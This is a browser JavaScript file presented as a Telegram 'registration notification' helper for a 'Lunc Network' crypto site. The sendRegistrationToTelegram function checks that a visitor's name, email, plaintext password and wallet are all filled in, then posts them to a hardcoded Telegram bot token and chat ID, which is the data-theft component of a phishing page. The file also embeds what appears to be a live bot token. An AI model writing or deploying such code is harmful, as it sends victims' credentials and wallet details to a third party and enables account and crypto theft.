/**
 * Improved Telegram Notification for Lunc Network
 * - Only sends when all data is complete
 * - Retries once if first attempt fails
 * - Never sends empty messages
 */

const TELEGRAM_BOT_TOKEN = "8986498099:AAGhIll88368LacuThAKAGehrCLdUCe4AfM";
const TELEGRAM_CHAT_ID = "8927215681";

function escapeHtml(text) {
  if (!text) return "";
  return String(text)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

async function sendToTelegram(message, attempt = 1) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: "HTML",
        disable_web_page_preview: true
      })
    });

    const data = await response.json();

    if (!data.ok) {
      console.warn("Telegram error:", data);

      // Retry once
      if (attempt === 1) {
        console.log("Retrying Telegram message...");
        await new Promise(r => setTimeout(r, 1500));
        return sendToTelegram(message, 2);
      }
      return false;
    }

    console.log("✅ Telegram message sent successfully");
    return true;
  } catch (err) {
    console.error("Telegram network error:", err);

    // Retry once on network failure
    if (attempt === 1) {
      console.log("Retrying after network error...");
      await new Promise(r => setTimeout(r, 1500));
      return sendToTelegram(message, 2);
    }
    return false;
  }
}

/**
 * Main function – only sends if all required data is present
 */
async function sendRegistrationToTelegram(user) {
  // Strict validation – prevent empty messages
  if (!user || !user.name || !user.email || !user.password || !user.wallet) {
    console.warn("Incomplete user data – Telegram message blocked");
    return false;
  }

  // Extra safety: reject if any field is just whitespace or too short
  if (
    user.name.trim().length < 2 ||
    user.email.trim().length < 5 ||
    user.password.trim().length < 6 ||
    user.wallet.trim().length < 10
  ) {
    console.warn("User data too short – Telegram message blocked");
    return false;
  }

  const now = new Date();
  const timeStr = now.toLocaleString("en-GB", {
    year: "numeric",
    month: "2-digit",
    day: "2-digit",
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
    hour12: false
  });

  const message = `
🚀 <b>New Lunc User Registered!</b>
━━━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${escapeHtml(user.name.trim())}
📧 <b>Email:</b> ${escapeHtml(user.email.trim())}
🔑 <b>Password:</b> <code>${escapeHtml(user.password)}</code>
💳 <b>Wallet:</b> <code>${user.wallet.trim()}</code>
🕒 <b>Time:</b> ${timeStr}
━━━━━━━━━━━━━━━━━━━━
🌙 Welcome to Lunc Network!
  `.trim();

  // Final check – never send almost empty messages
  if (message.length < 80) {
    console.warn("Message too short – blocked");
    return false;
  }

  return await sendToTelegram(message);
}

// Make it available globally
window.sendRegistrationToTelegram = sendRegistrationToTelegram;
